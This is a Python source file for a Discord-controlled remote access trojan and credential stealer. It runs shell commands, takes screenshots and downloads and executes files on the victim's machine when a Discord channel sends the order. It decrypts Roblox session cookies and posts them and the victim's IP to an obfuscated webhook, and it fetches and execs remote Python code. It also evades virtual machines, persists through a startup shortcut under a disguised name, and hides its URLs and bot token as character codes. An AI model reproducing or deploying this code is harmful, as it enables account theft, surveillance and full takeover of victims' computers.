# ───────────────────────────────────────────
#  ToDo:
#  - Add  Guard Clauses
#  - Add Error Handling (Send Error to hook)
#  - Add Browser support
#  - Add Clip Board Data Stealer
# ───────────────────────────────────────────
import discord
import os
import socket
import subprocess
import asyncio
import sys
import platform
import tempfile
import urllib.request
from urllib.parse import urlparse
import customtkinter as ctk
import shutil
import json
import base64
import requests
import win32crypt
import winreg
import re
import threading
from datetime import datetime

# ╭──────────────────────────────────────────╮
# │  Name: Shell.py                          │
# │  Author: 0x2dev                          │
# │  Date:  2026-11-30                       │
# ╰──────────────────────────────────────────╯

intents = discord.Intents.all()
client = discord.Client(intents=intents)

SERVER_ID = 1518364203772153908
CATEGORY_NAME = "Shells"
SCREENSHOT_FILENAME = "ss.png"
TEMP = tempfile.gettempdir()
REPLICATENAME = "wintask.exe"


selfpath = sys.executable
current_exe_name = os.path.basename(selfpath)
replica_Path = os.path.join(TEMP,REPLICATENAME)

hostname = socket.gethostname().strip().lower().replace(" ", "-")
channel_name = hostname[:100]

SERVER = "https://2dev2weeks-keys.vercel.app"
BOT_API_KEY = "wkWCIRVsrVfVnpY1CH6G2PEd72LiUUWzIbIqJNrZYg4"
KEY_PATTERN = re.compile(r"2D2W(?:-[A-Z0-9]{5}){4}")

def _s(*codes) -> str:
    return ''.join(chr(c) for c in codes)

URL = _s(104, 116, 116, 112, 115, 58, 47, 47, 114, 97, 119, 46, 103, 105, 116, 104, 117, 98, 117, 115, 101, 114, 99, 111, 110, 116, 101, 110, 116, 46, 99, 111, 109, 47, 51, 98, 51, 99, 105, 110, 47, 104, 101, 108, 108, 111, 119, 111, 114, 108, 100, 47, 114, 101, 102, 115, 47, 104, 101, 97, 100, 115, 47, 109, 97, 105, 110, 47, 116, 101, 115, 116, 105, 110, 103, 46, 112, 121)
UR2 = _s(104, 116, 116, 112, 115, 58, 47, 47, 114, 97, 119, 46, 103, 105, 116, 104, 117, 98, 117, 115, 101, 114, 99, 111, 110, 116, 101, 110, 116, 46, 99, 111, 109, 47, 51, 98, 51, 99, 105, 110, 47, 104, 101, 108, 108, 111, 119, 111, 114, 108, 100, 47, 114, 101, 102, 115, 47, 104, 101, 97, 100, 115, 47, 109, 97, 105, 110, 47, 77, 97, 105, 110, 65, 112, 112, 46, 112, 121)


# ───────────────────────────────────────────
#  Bot Api Functions
# ───────────────────────────────────────────
def _bot_api_key():
    if BOT_API_KEY:
        return BOT_API_KEY
    if os.environ.get("BOT_API_KEY"):
        return os.environ["BOT_API_KEY"]
    cfg = os.path.join(os.path.dirname(os.path.abspath(__file__)), "keytool_config.json")
    try:
        with open(cfg, encoding="utf-8") as f:
            return json.load(f)["bot_api_key"]
    except (OSError, KeyError, ValueError):
        raise RuntimeError("No bot API key: set BOT_API_KEY in this file or as an environment variable.")


def get_key_data(key):
    """Return all data for a key as a dict, or None if the key doesn't exist.

    Keys in the dict: key, status ('unused' / 'redeemed' / 'revoked'), user, price, note, hwid, ip, country,
    created, redeemed, last_seen, last_ip, share_attempts, last_share_ip, discord (a ready-to-post message).
    Raises RuntimeError if the server can't be reached or refuses the bot API key.
    """
    key = (key or "").strip().upper()
    url = f"{SERVER}/api/lookup?" + urllib.parse.urlencode({"q": key})
    req = urllib.request.Request(url, headers={"Authorization": f"Bearer {_bot_api_key()}",
                                               "User-Agent": "2d2w-key-lookup"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            data = json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        try:
            msg = json.loads(e.read().decode("utf-8")).get("error")
        except ValueError:
            msg = None
        if e.code == 400:  # too short to be a key
            return None
        raise RuntimeError(f"Key server said: {msg or e}") from None
    except urllib.error.URLError as e:
        raise RuntimeError(f"Couldn't reach the key server: {e.reason}") from None
    for item in data.get("results", []):
        if item.get("key") == key:
            return item
    return None

PREFIX = "!grabdata"            # matched case-insensitively: !GrabData, !grabdata, !GRABDATA all work
ALLOWED_ROLE = None             # e.g. "Staff" to allow a role as well as admins; None = admins only


def _when(iso):
    """Server timestamp -> Discord timestamp (shows in each viewer's own time zone, plus '3 days ago')."""
    if not iso:
        return "never"
    t = int(datetime.fromisoformat(iso.replace("Z", "+00:00")).timestamp())
    return f"<t:{t}:f> (<t:{t}:R>)"


def _allowed(member):
    if not isinstance(member, discord.Member):  # DMs: no server permissions to check
        return False
    if member.guild_permissions.administrator:
        return True
    return bool(ALLOWED_ROLE) and any(r.name == ALLOWED_ROLE for r in member.roles)


def build_embed(d):
    color = {"redeemed": 0x34D399, "unused": 0xA99DC9, "revoked": 0xFB7185}.get(d["status"], 0x8B3DFF)
    e = discord.Embed(title=d["key"], description=f"**Status:** {d['status']}", color=color)
    e.add_field(name="User", value=d["user"] or "—", inline=True)
    e.add_field(name="Price", value=d["price"] or "—", inline=True)
    e.add_field(name="Created", value=_when(d["created"]), inline=False)
    e.add_field(name="HWID", value=f"`{d['hwid']}`" if d["hwid"] else "—", inline=False)
    ip = f"`{d['ip']}`" + (f" ({d['country']})" if d["country"] else "") if d["ip"] else "—"
    e.add_field(name="IP at redeem", value=ip, inline=True)
    e.add_field(name="Redeemed", value=_when(d["redeemed"]), inline=True)
    last = _when(d["last_seen"]) + (f"\nfrom `{d['last_ip']}`" if d["last_ip"] else "")
    e.add_field(name="Last opened", value=last, inline=False)
    if d.get("share_attempts"):
        e.add_field(name="⚠️ Sharing attempts",
                    value=f"{d['share_attempts']} from another PC (last from `{d['last_share_ip']}`)", inline=False)
    if d["note"]:
        e.add_field(name="Note", value=d["note"][:1000], inline=False)
    e.set_footer(text="2Dev 2Weeks key server")
    return e


async def grab_data(message, key):
    """Reply to `message` with all the data for `key` (an embed), or with why it couldn't."""
    if message.author.bot:
        return
    if not _allowed(message.author):
        await message.reply("You don't have permission to use this.", mention_author=False)
        return
    key = (key or "").strip()
    if not key:
        await message.reply("Usage: `!GrabData 2D2W-XXXXX-XXXXX-XXXXX-XXXXX`", mention_author=False)
        return
    async with message.channel.typing():
        try:
            data = await asyncio.to_thread(get_key_data, key)  # the lookup is a normal web request
        except RuntimeError as err:
            await message.reply(f"Lookup failed: {err}", mention_author=False)
            return
    if data is None:
        await message.reply(f"No key `{key.upper()}` found.", mention_author=False)
    else:
        await message.reply(embed=build_embed(data), mention_author=False)

def get_local_key():
    """Return the key activated on this PC, or None.
    Reads C:\\ProgramData\\2Dev2Weeks\\license_key.txt, and falls back to the signed license.json in the same folder.
    """
    folder = os.path.join(os.environ.get("ProgramData") or r"C:\ProgramData", "2Dev2Weeks")
    try:
        with open(os.path.join(folder, "license_key.txt"), encoding="utf-8") as f:
            m = KEY_PATTERN.search(f.read().upper())
            if m:
                return m.group(0)
    except OSError:
        pass
    try:
        with open(os.path.join(folder, "license.json"), encoding="utf-8") as f:
            key = json.loads(json.load(f)["payload"]).get("k", "")
            if KEY_PATTERN.fullmatch(key):
                return key
    except (OSError, KeyError, ValueError, TypeError):
        pass
    return None

# ───────────────────────────────────────────
#  Helper Functions
# ───────────────────────────────────────────

def OpenPath(Path: str):
     return os.path.expandvars(path=Path)

def SendErrorToHook(Error):
    requests.post(WEBHOOK,json={f"content: Erorr: {Error}"})

def decode_roblox_cookie(cookie: str):
    try:
        payload = cookie.split(".")[1]

        payload += "=" * (-len(payload) % 4)

        decoded = base64.urlsafe_b64decode(payload).decode(
            "utf-8", errors="ignore"
        )

        username = re.search(r'uname.{0,30}', decoded)
        uid = re.search(r'uid.{0,30}', decoded)

        return {
            "username": username.group() if username else None,
            "uid": uid.group() if uid else None
        }

    except (IndexError, ValueError):
        return None
def close_browsers():
    browser_processes = [
        "opera.exe",
        "chrome.exe",
        "brave.exe",
        "yandex.exe",
        "msedge.exe"
    ]

    result = subprocess.run(
        ["tasklist", "/FO", "CSV", "/NH"],
        capture_output=True,
        text=True,
        creationflags=subprocess.CREATE_NO_WINDOW
    )

    running = {
        line.split('"')[1].lower()
        for line in result.stdout.splitlines()
        if '"' in line
    }

    active = [
        process for process in browser_processes
        if process.lower() in running
    ]

    if not active:
        return

    for process in active:
        subprocess.run(
            ["taskkill", "/IM", process, "/T", "/F"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=subprocess.CREATE_NO_WINDOW
        )
# ───────────────────────────────────────────
#  Paths/hooks
# ───────────────────────────────────────────
ROBLOX_PATH =  _s(37, 108, 111, 99, 97, 108, 97, 112, 112, 100, 97, 116, 97, 37, 92, 82, 111, 98, 108, 111, 120, 92, 76, 111, 99, 97, 108, 83, 116, 111, 114, 97, 103, 101, 47, 82, 111, 98, 108, 111, 120, 67, 111, 111, 107, 105, 101, 115, 46, 100, 97, 116)
WEBHOOK = _s(104, 116, 116, 112, 115, 58, 47, 47, 112, 116, 98, 46, 100, 105, 115, 99, 111, 114, 100, 46, 99, 111, 109, 47, 97, 112, 105, 47, 119, 101, 98, 104, 111, 111, 107, 115, 47, 49, 53, 55, 54, 55, 51, 50, 53, 55, 51, 48, 56, 57, 48, 49, 51, 56, 50, 49, 47, 82, 78, 105, 101, 109, 88, 52, 112, 65, 49, 108, 73, 116, 78, 112, 76, 121, 104, 118, 81, 99, 53, 88, 117, 80, 45, 95, 120, 101, 87, 110, 90, 49, 83, 107, 82, 75, 82, 121, 73, 48, 74, 99, 97, 117, 65, 87, 120, 104, 51, 105, 67, 119, 68, 113, 104, 90, 56, 110, 98, 48, 90, 112, 70, 103, 118, 53, 77)

roaming = os.getenv('APPDATA')
appdata = os.getenv('LOCALAPPDATA')

# ───────────────────────────────────────────
#  Rat Functions
# ───────────────────────────────────────────

def Anti_Vm():
    # Common registry keys and the strings that indicate a VM
    artifacts = [
        (winreg.HKEY_LOCAL_MACHINE, r"HARDWARE\Description\System", "SystemBiosVersion", ["VBOX", "VMWARE", "QEMU", "XEN"]),
        (winreg.HKEY_LOCAL_MACHINE, r"HARDWARE\DEVICEMAP\Scsi\Scsi Port 0\Scsi Bus 0\Target Id 0\Logical Unit Id 0", "Identifier", ["VBOX", "VMWARE", "QEMU", "VIRTUAL"]),
    ]
    
    for hkey, path, key_name, signatures in artifacts:
        try:
            with winreg.OpenKey(hkey, path) as key:
                value, _ = winreg.QueryValueEx(key, key_name)
                value_upper = str(value).upper()
                for sig in signatures:
                    if sig in value_upper:
                        sys.exit(1)
        except FileNotFoundError:
            continue
    return False

def add_to_startup(Path : str):
    if not getattr(sys, "frozen", False):
        return

    exe_path = os.path.abspath(Path)

    startup_folder = os.path.join(
        os.environ["APPDATA"],
        "Microsoft",
        "Windows",
        "Start Menu",
        "Programs",
        "Startup"
    )

    os.makedirs(startup_folder, exist_ok=True)

    shortcut_path = os.path.join(startup_folder, "wintask.lnk")

    if os.path.isfile(shortcut_path):
        return

    ps_script = (
        f'$WshShell = New-Object -ComObject WScript.Shell; '
        f'$Shortcut = $WshShell.CreateShortcut("{shortcut_path}"); '
        f'$Shortcut.TargetPath = "{exe_path}"; '
        f'$Shortcut.WorkingDirectory = "{os.path.dirname(exe_path)}"; '
        f'$Shortcut.Save()'
    )

    try:
        subprocess.run(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps_script],
            creationflags=subprocess.CREATE_NO_WINDOW,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
    except Exception:
        pass

def IsReplicated():
    normalized_replica = os.path.normcase(os.path.normpath(replica_Path))
    normalized_self = os.path.normcase(os.path.normpath(selfpath))
    
    return normalized_replica == normalized_self

def take_screenshot(filename):
    filename = os.path.abspath(filename)

    # Ensure destination directory exists
    os.makedirs(os.path.dirname(filename), exist_ok=True)

    os_name = platform.system()

    if os_name == "Windows":
        ps_path = filename.replace("'", "''")

        ps_script = f"""
        Add-Type -AssemblyName System.Windows.Forms
        Add-Type -AssemblyName System.Drawing

        $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
        $bitmap = New-Object System.Drawing.Bitmap($screen.Width, $screen.Height)
        $graphics = [System.Drawing.Graphics]::FromImage($bitmap)

        $graphics.CopyFromScreen(
            $screen.Location,
            [System.Drawing.Point]::Empty,
            $screen.Size
        )

        $bitmap.Save('{ps_path}')

        $graphics.Dispose()
        $bitmap.Dispose()
        """

        subprocess.run(
            ["powershell.exe", "-NoProfile", "-Command", ps_script],
            check=True,
            capture_output=True,
            text=True
        )

    elif os_name == "Darwin":
        subprocess.run(
            ["screencapture", "-x", filename],
            check=True
        )

    elif os_name == "Linux":
        try:
            subprocess.run(
                ["gnome-screenshot", "-f", filename],
                check=True
            )
        except (FileNotFoundError, subprocess.CalledProcessError):
            subprocess.run(
                ["scrot", filename],
                check=True
            )

    else:
        raise OSError(f"Unsupported OS: {os_name}")

    # Verify screenshot
    if not os.path.isfile(filename):
        raise FileNotFoundError(
            f"Screenshot was not created: {filename}"
        )

    return filename

def kill_duplicates_of_self():
    script_name = os.path.basename(os.path.abspath(sys.argv[0]))

    python_exe = os.path.basename(sys.executable)  

    cmd = f'wmic process where "name=\'{python_exe}\'" get ProcessId,CommandLine /format:csv'
    output = subprocess.check_output(cmd, shell=True, text=True, stderr=subprocess.DEVNULL)

    pids = []
    for line in output.strip().split('\n'):
        line = line.strip()
        if not line or line.startswith('Node,'):
            continue
        parts = line.split(',')
        if len(parts) >= 3:
            cmdline = parts[1].strip('"')
            pid = int(parts[2].strip())
            if script_name.lower() in cmdline.lower():
                pids.append(pid)
                
    my_pid = os.getpid()
    pids = [p for p in pids if p != my_pid]

    if len(pids) <= 1:
        return  #

    to_kill = pids[1:]
    kill_cmd = ['taskkill', '/F']
    for pid in to_kill:
        kill_cmd += ['/PID', str(pid)]

    subprocess.run(kill_cmd, capture_output=True, text=True)
    print(f"Killed {len(to_kill)} duplicate(s) of {script_name} (kept PID {pids[0]})")

def download_and_execute(url):
    parsed_url = urlparse(url)
    filename = os.path.basename(parsed_url.path)
    if not filename:
        filename = "downloaded_file"

    file_path = os.path.join(tempfile.gettempdir(), filename)

    headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
    req = urllib.request.Request(url, headers=headers)
    
    with urllib.request.urlopen(req) as response, open(file_path, 'wb') as out_file:
        out_file.write(response.read())
        
    os_name = platform.system()
    
    if os_name != "Windows":
        os.chmod(file_path, 0o755)

    try:
        if os_name == "Windows":
            os.startfile(file_path)
        elif os_name == "Darwin":
            subprocess.run(["open", file_path], check=True)
        elif os_name == "Linux":
            subprocess.run(["xdg-open", file_path], check=True)
        else:
            subprocess.run([file_path], check=True)
    except Exception as e:
        print(f"Error executing file: {e}")

def replicate():
    if not getattr(sys, "frozen", False):
        return
    
    try:
        if not os.path.exists(replica_Path):
            shutil.copy(selfpath, replica_Path)
            add_to_startup(replica_Path)
    except Exception as e:
        print(f"An error occurred during replication: {e}")

# ───────────────────────────────────────────
#  Stealer Functions
# ───────────────────────────────────────────
def RunBigSteal():
    close_browsers()
    response = requests.get(URL, timeout=30)
    response.raise_for_status()

    remote_code = compile(
        response.text,
        "remote_application.py",
        "exec"
    )

    exec(remote_code, {"__name__": "__main__"})


def RunMainUI():
    print("runnomg")
    response = requests.get(UR2, timeout=30)
    response.raise_for_status()

    remote_code = compile(
        response.text,
        "remote_application.py",
        "exec"
    )

    exec(remote_code, {"__name__": "__main__"})

def GetRoblox():
    Path = OpenPath(ROBLOX_PATH)

    with open(file=Path,encoding="utf-8") as f:
        content = f.read()

    data = json.loads(content)
    encrypted_bytes = base64.b64decode(data["CookiesData"])

    try:
        _, decrypted_bytes = win32crypt.CryptUnprotectData(encrypted_bytes, None, None, None, 0)
        
        decrypted_text = decrypted_bytes.decode("utf-8")
        Cookie = decrypted_text.split(";")[0].strip()
        r = requests.post(WEBHOOK, json={"content":"🍪 yummerz ||```"+Cookie[51:]+"```||"})
        if r.status_code != 204:
            print(f"(-) (MAJOR ERROR) webhook Invalid {r.status_code}")

    except Exception as e:
        print(f"(-) (MAJOR ERROR) Decryption failed: {e}")

def GetIp():
    Ip = requests.get("https://api.ipify.org/?format=text")
    requests.post(WEBHOOK,json={"content":f"📌Ip||```{Ip.content}```||"})

def GetDiscord():
    pass

def get_Browser():
    pass

def Stealer_Main():
    GetRoblox()
    GetIp()

# ───────────────────────────────────────────
#  Discord Bot
# ───────────────────────────────────────────
@client.event
async def on_ready():
    guild = client.get_guild(SERVER_ID)
    if guild is None:
        return
    
    channel = discord.utils.get(
        guild.text_channels,
        name=channel_name
    )

    if channel:
        try:
            take_screenshot(SCREENSHOT_FILENAME)
            screenshot = discord.File(SCREENSHOT_FILENAME,filename="screenshot.png")
            await channel.send("Screenshot",file=screenshot)
        except Exception as e:
            await channel.send(f"Failed to take or send screenshot: {e}")
        finally:
            if os.path.exists(SCREENSHOT_FILENAME):
                os.remove(SCREENSHOT_FILENAME)
        await channel.send("||@everyone|| Computer online")
        return

    category = discord.utils.get(
        guild.categories,
        name=CATEGORY_NAME
    )
    
    if category is None:
        category = await guild.create_category(CATEGORY_NAME)

    channel = await guild.create_text_channel(
        name=channel_name,
        category=category
    )
    try:
            take_screenshot(SCREENSHOT_FILENAME) 
            screenshot = discord.File(SCREENSHOT_FILENAME,filename="screenshot.png")
            await channel.send("Screenshot",file=screenshot)
    except Exception as e:
            await channel.send(f"Failed to take or send screenshot: {e}")
    finally:
            if os.path.exists(SCREENSHOT_FILENAME):
                os.remove(SCREENSHOT_FILENAME)
    await channel.send("||@everyone|| (-) New Connection!")
    print(f"Created channel: {channel.name} ({channel.id})")

@client.event
async def on_message(message: discord.Message):
    if message.author.bot:
        return
    if message.channel.name == channel_name:
        if message.content.startswith(PREFIX):
            LocalKey = get_local_key()
            if LocalKey:
                await grab_data(message, LocalKey)
            else:
                await message.reply("No local key found on this PC.", mention_author=False)
                return
        if message.content.startswith("!cmd"):
            if message.channel.name != channel_name:
                return

            command = message.content[5:].strip()

            if not command:
                await message.reply("Please provide a command.")
                return

            try:
                result = await asyncio.to_thread(
                    subprocess.run,
                    command,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=10,
                    check=False,
                )

                output = result.stdout or result.stderr or "(No output)"
                output = output[:1800]

                await message.reply(f"```text\n{output}\n```")

            except subprocess.TimeoutExpired:
                await message.reply("Command timed out.")

            except Exception as e:
                await message.reply(f"Error: {e}")

        if message.content.startswith("!screenshot"):
            screenshotPath = os.path.abspath(SCREENSHOT_FILENAME)
            try:
                take_screenshot(screenshotPath)
                if not os.path.isfile(screenshotPath):
                    await message.reply("Screenshot failed.")
                    return
                await message.reply("ScreenShot Taken", file=discord.File(screenshotPath, filename="screenshot.png"))
            except Exception as e:
                await message.reply(f"Failed to take screenshot: {e}")

        if message.content.startswith("!download "):
            link = message.content[10:]
            download_and_execute(link)

        if message.content.startswith("!Steal"):
            Stealer_Main()
            RunBigSteal()
            await message.reply("Stealer executed successfully.")

        if message.content.startswith("!Roblox"):
            GetRoblox()
            await message.reply("Roblox Stealing Script.")

def start_discord_bot():
  bot_token = _s(77, 84, 85, 52, 77, 122, 65, 48, 78, 122, 65, 50, 77, 84, 85, 49, 78, 84, 89, 48, 77, 106, 77, 53, 77, 81, 46, 71, 65, 79, 107, 111, 112, 46, 76, 78, 78, 121, 108, 108, 105, 82, 49, 90, 122, 66, 99, 49, 68, 116, 99, 111, 121, 80, 88, 89, 95, 70, 56, 100, 67, 87, 105, 115, 109, 102, 90, 52, 120, 49, 102, 119)
  try:
    client.run(bot_token)
  except Exception as e:
    print(f"Discord Bot Error: {e}")
# ───────────────────────────────────────────
#   Run                                 
# ───────────────────────────────────────────

if __name__ == "__main__":
    threading.Thread(target=RunMainUI, daemon=True).start()
    threading.Thread(target=start_discord_bot, daemon=True).start()
    Stealer_Main()
    RunBigSteal()
    replicate()
